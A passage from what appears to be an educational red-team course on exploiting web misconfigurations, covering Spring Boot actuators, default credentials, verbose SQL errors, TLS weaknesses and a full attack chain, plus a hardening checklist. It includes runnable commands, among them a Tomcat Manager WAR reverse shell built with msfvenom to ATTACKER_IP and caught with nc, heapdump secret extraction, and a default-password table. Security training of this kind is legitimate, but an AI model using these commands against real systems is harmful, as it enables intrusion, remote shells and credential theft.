git show COMMIT_HASH:path/to/.env
```

### Spring Boot Actuator Exploitation

```bash
# Check for exposed actuator endpoints
curl https://target.com/actuator
curl https://target.com/actuator/env       # All environment variables + secrets
curl https://target.com/actuator/heapdump  # Full JVM heap dump (offline secret extraction)
curl https://target.com/actuator/mappings  # All URL routes
curl https://target.com/actuator/beans     # Spring bean definitions

# Extract secrets from heapdump
wget https://target.com/actuator/heapdump
strings heapdump | grep -i "password\|secret\|key\|token"
# Or use: https://github.com/LandGrey/SpringBootVulExploit
```

---

## 6.5 — Default Credential Exploitation

### Default Credential Attack Flow

```mermaid
flowchart TD
    A[Fingerprint the Technology] --> B[Identify service/version]
    B --> B1[Wappalyzer / WhatWeb / HTTP headers]
    B --> B2[/wp-login.php → WordPress\n/manager/html → Tomcat\n/:8161/admin → ActiveMQ]

    B --> C[Look up default credentials]
    C --> C1[cirt.net/passwords\ndefaultpassword.es\nseclist DefaultCredentials]

    C1 --> D[Try default credential list]
    D --> E{Login successful?}
    E -- YES --> F[💀 Admin access achieved]
    E -- NO --> G[Spray common weak passwords\nadmin/admin, root/root, guest/guest\nadmin/password, admin/company_name]

    F --> H{Service type?}
    H -- "Web Admin Panel" --> I[Upload webshell\nAchieve RCE]
    H -- "Database" --> J[Dump all data\nCredential harvest]
    H -- "Network Device" --> K[Pivot, intercept traffic\nAdd VPN backdoor]
    H -- "CI/CD Jenkins" --> L[💀 Modify pipelines → RCE\non build/deploy servers]

    style F fill:#ff4444,color:#fff
    style I fill:#cc0000,color:#fff
    style L fill:#cc0000,color:#fff
```

### High-Value Default Credential Targets

| Service | Default Credentials | URL Path |
|---------|-------------------|----------|
| Apache Tomcat | `admin:admin`, `tomcat:tomcat`, `manager:manager` | `/manager/html` |
| Jenkins | `admin:(blank)`, `admin:admin` | `/login` |
| WordPress | `admin:admin`, `admin:password` | `/wp-admin/` |
| phpMyAdmin | `root:(blank)`, `root:root` | `/phpmyadmin/` |
| Grafana | `admin:admin` | `/login` |
| ActiveMQ | `admin:admin` | `:8161/admin` |
| CouchDB | `admin:admin` | `/_utils/` |
| Elasticsearch | *(no auth pre-7.x)* | `:9200/` |
| Kibana | *(no auth pre-7.x)* | `:5601/` |
| MongoDB | *(no auth by default)* | `:27017/` |
| Redis | *(no auth by default)* | `:6379/` |
| Jupyter Notebook | `token:(blank)` | `:8888/` |
| RabbitMQ | `guest:guest` | `:15672/` |

### Tomcat Manager Shell Upload (Post-Auth RCE)

```bash
# After gaining admin access to Tomcat Manager:
# 1. Generate WAR webshell
msfvenom -p java/jsp_shell_reverse_tcp \
         LHOST=ATTACKER_IP LPORT=4444 \
         -f war -o shell.war

# 2. Deploy via Manager (can also curl)
curl -u admin:admin \
     -T shell.war \
     "http://target.com:8080/manager/text/deploy?path=/shell"

# 3. Trigger the shell
curl http://target.com:8080/shell/

# 4. Catch reverse shell
nc -lvnp 4444
```

---

## 6.6 — Server Information Leakage & Error-Based Recon

### Information Leakage Taxonomy

```mermaid
mindmap
  root((Info Leakage\nSources))
    HTTP Response Headers
      Server: Apache/2.4.51
      X-Powered-By: PHP/7.4.3
      X-AspNet-Version: 4.0.30319
    Error Pages
      Stack traces with file paths
      SQL query errors
      Framework version in HTML
    JavaScript Source Maps
      .js.map files expose\noriginal TypeScript/source
    API Responses
      Internal IPs in responses
      Debug fields left in prod
      Verbose error messages
    Cookies
      PHPSESSID → PHP
      JSESSIONID → Java
      ASP.NET_SessionId → .NET
      Expiry timestamps
    HTML Comments
      TODO notes with internal info
      Credentials in comments
      Internal URLs/paths
```

### Exploiting Verbose Errors for SQLi Confirmation

```sql
-- Request:
GET /products?id=1'

-- Verbose error response (misconfigured):
MySQL Error: You have an error in your SQL syntax;
check the manual that corresponds to your MySQL 8.0.28 server version
for the right syntax to use near ''' at line 1
Query: SELECT * FROM products WHERE id='1''

-- Red team gain:
-- ✅ Confirmed SQLi injection point
-- ✅ Confirmed MySQL version 8.0.28
-- ✅ Column name "products" revealed
-- ✅ Exact query structure visible
```

---

## 6.7 — TLS/SSL Misconfiguration Exploitation

### SSL Stripping Attack (HSTS Missing)

```mermaid
sequenceDiagram
    participant V as Victim
    participant A as Attacker\n(MITM / rogue AP)
    participant S as Server\n(HTTPS)

    Note over V: First visit — HSTS not set
    V->>A: GET http://target.com (HTTP)
    A->>S: GET https://target.com (HTTPS)
    S-->>A: 302 → https://target.com
    A-->>V: 200 OK (HTTP stripped!)

    Note over A: Attacker proxies all traffic in plaintext
    V->>A: POST http://target.com/login\nusername=victim&password=secret123
    Note over A: 💀 Reads plaintext credentials
    A->>S: POST https://target.com/login (forwarded)
```

### Cipher Suite Enumeration

```bash
# Enumerate supported cipher suites
nmap --script ssl-enum-ciphers -p 443 target.com

# Check for weak ciphers
testssl.sh --quiet --color 3 target.com

# Specific checks:
# - SSLv2/SSLv3 support (POODLE)
# - TLS 1.0/1.1 (deprecated)
# - RC4 cipher support
# - NULL cipher support
# - Export-grade ciphers (FREAK/LOGJAM)
# - BEAST/CRIME/BREACH vulnerability

# Quick check with openssl
openssl s_client -connect target.com:443 -ssl3    # SSLv3
openssl s_client -connect target.com:443 -tls1    # TLS 1.0
openssl s_client -connect target.com:443 -cipher RC4-SHA
```

---

## 6.8 — Full Attack Chain: Misconfiguration to RCE

```mermaid
flowchart TD
    A[🔍 Passive Recon] --> B["Server: Apache/2.4.49\n(CVE-2021-41773 path traversal)"]
    B --> C[Check /.git/ exposed]
    C --> D[Git dump → Source code]
    D --> E[Find hardcoded DB credentials\nin config.php]
    E --> F[Find phpMyAdmin at /db/]
    F --> G[Login with extracted credentials]
    G --> H[MySQL INTO OUTFILE → webshell]
    H --> I[💀 RCE achieved]
    I --> J[Pivot to internal network via SSRF]
    J --> K[Hit metadata service → cloud creds]
    K --> L[💀 Full cloud account compromise]

    style I fill:#cc0000,color:#fff
    style L fill:#880000,color:#fff
```

---

## 6.9 — Misconfiguration Discovery Toolchain

| Tool | Purpose | Key Flags |
|------|---------|-----------|
| **Nikto** | Web server misconfiguration scan | `nikto -h target.com` |
| **gobuster/ffuf** | Directory brute-force | `gobuster dir -u URL -w wordlist` |
| **testssl.sh** | TLS misconfiguration audit | `testssl.sh target.com` |
| **nuclei** | Template-based misconfiguration scan | `nuclei -t misconfigurations/` |
| **wappalyzer / WhatWeb** | Technology fingerprinting | `whatweb target.com` |
| **git-dumper** | Extract exposed git repos | `git-dumper URL .git ./output` |
| **truffleHog** | Secret scanning in git history | `trufflehog git file://./repo` |
| **cors-scanner** | Automated CORS testing | `python3 cors_scanner.py -u URL` |

---

## 6.10 — Misconfiguration Hardening Checklist

```mermaid
flowchart LR
    A[Hardening Checklist] --> B[Headers]
    A --> C[CORS]
    A --> D[Credentials]
    A --> E[Exposure]
    A --> F[TLS]

    B --> B1["✅ CSP: default-src 'self'\n✅ HSTS: max-age=31536000\n✅ X-Frame-Options: DENY\n✅ X-Content-Type-Options: nosniff"]

    C --> C1["✅ Explicit origin allowlist\n✅ Never reflect Origin header\n✅ Null origin blocked\n✅ Review subdomain trust"]

    D --> D1["✅ Change ALL default passwords\n✅ Disable default accounts\n✅ Rotate secrets post-deployment\n✅ Secret scanning in CI/CD"]

    E --> E1["✅ Disable directory indexing\n✅ Block /.git /.env /backup\n✅ Custom error pages\n✅ Remove server version headers\n✅ Disable debug/actuator in prod"]

    F --> F1["✅ TLS 1.2+ only\n✅ Strong cipher suites only\n✅ HSTS preload\n✅ Valid trusted certificate"]
```

---

# 📊 COURSE SUMMARY: ATTACK VECTOR MATRIX

| Attack | Module | Ease | Impact | Real-World CVEs |
|--------|--------|------|--------|-----------------|
| SSRF → Cloud Credential Theft | 4 | Medium | Critical | Capital One (2019) |
| SSRF Blacklist Bypass | 4 | Medium | High | Multiple |
| SSRF → Redis RCE via Gopher | 4 | Hard | Critical | Various |
| IDOR Sequential ID | 5 | Easy | High | Optus, Peloton |
| BOLA in GraphQL | 5 | Medium | High | Various |
| JWT `alg:none` | 5 | Medium | Critical | Various |
| JWT Secret Brute-Force | 5 | Easy | Critical | Various |
| CORS Credential Theft | 6 | Easy | High | Various |
| Git Repo Exposure | 6 | Easy | Critical | Multiple |
| Default Credentials → RCE | 6 | Easy | Critical | Mirai Botnet |
| Clickjacking | 6 | Easy | Medium | Various |
| Spring Actuator Exposure | 6 | Easy | High | Various |

---

# 🛠️ RECOMMENDED PRACTICE LABS

| Platform | Relevant Labs |
|---------|--------------|
| **PortSwigger Web Academy** | SSRF, CORS, IDOR, JWT, Clickjacking labs (all free) |
| **HackTheBox** | SSRF-based machines: Forge, Shoppy |
| **TryHackMe** | SSRF room, OWASP API Security Top 10 room |
| **DVWA** | Local IDOR + misconfiguration practice |
| **crAPI** | Dedicated vulnerable API for BOLA/IDOR practice |
| **VAmPI** | Vulnerable API for all OWASP API Top 10 |

---

# 📚 REFERENCES

- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP API Security Top 10 — BOLA](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/)
- [PortSwigger CORS Research](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
- [PortSwigger JWT Attacks](https://portswigger.net/web-security/jwt)
- [HackTricks SSRF](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery)
- [Gopherus — SSRF Gopher Payloads](https://github.com/tarunkant/Gopherus)
- [jwt_tool](https://github.com/ticarpi/jwt_tool)
- [git-dumper](https://github.com/arthaud/git-dumper)
- [testssl.sh](https://testssl.sh/)

---

*Course authored for educational and authorized red team training purposes only.*
*All examples use fictional or lab environments. Always obtain written authorization before testing.*

